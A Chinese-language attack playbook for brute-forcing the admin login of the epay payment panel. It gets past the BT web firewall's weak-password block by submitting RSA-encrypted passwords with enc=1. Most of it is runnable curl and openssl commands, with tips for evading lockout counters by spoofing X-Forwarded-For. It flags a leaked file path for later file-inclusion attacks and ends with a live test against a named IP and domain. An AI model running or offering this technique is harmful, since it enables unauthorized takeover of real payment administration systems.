# epay 后台登录：宝塔WAF 弱口令拦截 → RSA 公钥 + enc=1 绕过

## 1. 判据与原理

epay 后台 `/admin/` 是 SPA，登录口令由前端 JS 用服务端下发的 RSA 公钥加密后再提交，服务端接受 `enc=1` 的密文口径。宝塔网站防火墙（BTWAF）开启「弱口令拦截」时，只看 `password` 字段是否等于常见弱口令表（`123456`、`admin`、`12345678`…），命中即整包 403。

于是同一条口令有两个结果：

| 口径 | 请求 | 回显 |
|---|---|---|
| 明文（被 WAF 看穿） | `username=admin&password=123456`（或 md5） | `403`，正文「您的登录所使用的密码为弱密码，已被管理员拦截」 |
| 加密（WAF 看不懂） | `username=admin&password=<b64(RSA-PKCS1("123456"))>&enc=1` | `200 {"code":400,"msg":"用户名或密码错误，你还可以尝试4次"}` |

第二条落到应用层 = 弱口令可以正常参与校验，爆破字典不受 WAF 弱口令表限制。

## 2. 前置条件

- 目标站点装着宝塔网站防火墙且开启弱口令拦截（用第 1 步的 403 对照确认）。
- 全程复用同一个 Cookie jar：失败计数与会话/IP 绑定，先 `GET /admin/` 建会话。
- CDN 干扰时用 `curl --connect-to <host>:443:<源站IP>:443` 钉死源站；纯 IP 可达时也可 `-H "Host: <vhost>"` 直连并加 `--noproxy '*'`，必要时挂出口代理。
- 公钥接口要求 `X-Requested-With` / `Origin` / `Referer` 三头齐全，否则回 `200`/约 30 字节空响应（WAF 头部校验），不是接口不存在。

## 3. 复现步骤

```bash
BASE=https://TARGET; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
JAR=cj.txt
# 多 vhost/源站直连时：加 --connect-to "$BASE_HOST:443:$ORIGIN_IP:443"，或 -H "Host: $VHOST" --noproxy '*'

# 0) 取会话（后续所有请求带同一个 jar）
curl -sk -A "$UA" -c "$JAR" -b "$JAR" "$BASE/admin/" -o /dev/null -w '%{http_code}\n'

# 1) 对照：明文弱口令应被 WAF 403
curl -sk -A "$UA" -b "$JAR" -c "$JAR" -o /dev/null -w '%{http_code}\n' \
  --data 'username=admin&password=123456' "$BASE/admin/auth/login"

# 2) 取公钥（三个头必须齐全）
curl -sk -A "$UA" -b "$JAR" -c "$JAR" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Origin: $BASE" -H "Referer: $BASE/admin/" \
  "$BASE/admin/auth/getPublicKey" -o pk.json
python3 -c 'import json;print(json.load(open("pk.json"))["data"]["public_key"])' > pk.pem

# 3) RSA-PKCS1 加密 → base64 → urlencode
ENC=$(printf %s 123456 | openssl pkeyutl -encrypt -pubin -inkey pk.pem \
        -pkeyopt rsa_padding_mode:pkcs1 | base64 -w0 \
      | python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.stdin.read().strip(),safe=""))')

# 4) 带 enc=1 提交
curl -sk -A "$UA" -b "$JAR" -c "$JAR" -D - \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Requested-With: XMLHttpRequest' -H "Origin: $BASE" -H "Referer: $BASE/admin/" \
  -H 'X-Forwarded-For: 10.66.77.88' \
  --data "username=admin&password=$ENC&enc=1" "$BASE/admin/auth/login"
```

## 4. 判读

- `200` + `{"code":400,"msg":"用户名或密码错误，你还可以尝试4次"}` → 已穿过 WAF，管道可用，继续换字典。
- `200` + `{"code":0,...}` → 口令正确，jar 里的 Cookie 即后台会话。
- `403` + 弱密码文案 → `enc=1` 丢了 / 密文不可解 / 没走本口径。
- `200` + 约 30 字节空响应（getPublicKey）→ 三头没带齐，被 WAF 空打。

## 5. 失败计数与锁定（附带情报）

- 计数按会话/IP 递减（`…还可以尝试4次` → `3` → …），耗尽后返回「尝试次数已用完，请删除 `runtime/admin_login.lock` 后重试」。
- 若别处已把次数打空，会直接回 `{"code":400,"msg":"多次登录失败，暂时禁止登录。可删除 runtime\/admin_login.lock 文件解除限制"}` —— 这是**全局文件锁**（TTL 约 30~60 分钟），不是永久封禁，也不是通道失效。
- 锁定文案直接暴露站点绝对路径 `runtime/admin_login.lock`（Yii2 runtime 目录），可顺手记入资产画像；若后续拿到 LFI/文件写，该路径是现成的落点参考。
- 想延长可试空间：慢速（数秒一发）打在计数复位窗口内，或伪造 `X-Forwarded-For` 换计数维度（视服务端取 IP 的实现而定）。

## 6. 常见失败原因

1. `ENC` 用了 `rsa_padding_mode:oaep` 或漏了 base64/urlencode → 解密失败，回显与口令错一致，容易误判为「字典不对」。
2. 每次请求新建会话 → cookie 丢、计数被重置，看不出递减规律。
3. 公钥接口要求 `X-Requested-With` / `Origin` / `Referer`，缺了会回 200/30B 空响应（极易误判成"接口不存在/WAF 全拦"）。
4. 站点未开弱口令拦截 → 明文也能过，本手法无收益但无副作用。
5. CDN 场景没用 `--connect-to`，回显来自边缘节点，源站计数不共享。
6. 一上来就回 400 锁提示 → 别当成"绕过失败"，等锁过期再打（通道已证明）。

## 7. 第二靶标实测（Host 伪造直连，2026-11-04）

同一套 epay 代码在另一 vhost 上复现，走 `43.254.106.204:443` + `Host: wfkaw.luofk.com`、`--noproxy '*'`：

- `GET /admin/` → `200`, 6304B（EPAY 后台登录页，入口公网可达）。
- `GET /admin/auth/getPublicKey` 不带三头 → `200`, 30B（空）；带齐三头 → `200`, 510B, `{"code":1,"data":{"public_key":"-----BEGIN PUBLIC KEY-----..."}}` —— 缺头/带头的差分直接证明这是 WAF 头部校验。
- `POST /admin/auth/login`（`username=admin&password=<b64(PKCS1(pub,pw))>&enc=1` + `X-Forwarded-For: 10.66.77.88`）→ `{"code":400,"msg":"多次登录失败，暂时禁止登录。可删除 runtime\/admin_login.lock 文件解除限制"}`：密文被登录逻辑消费（不是「用户名或密码错误」），通道与 WAF 绕过成立，只被全局 runtime 锁挡住。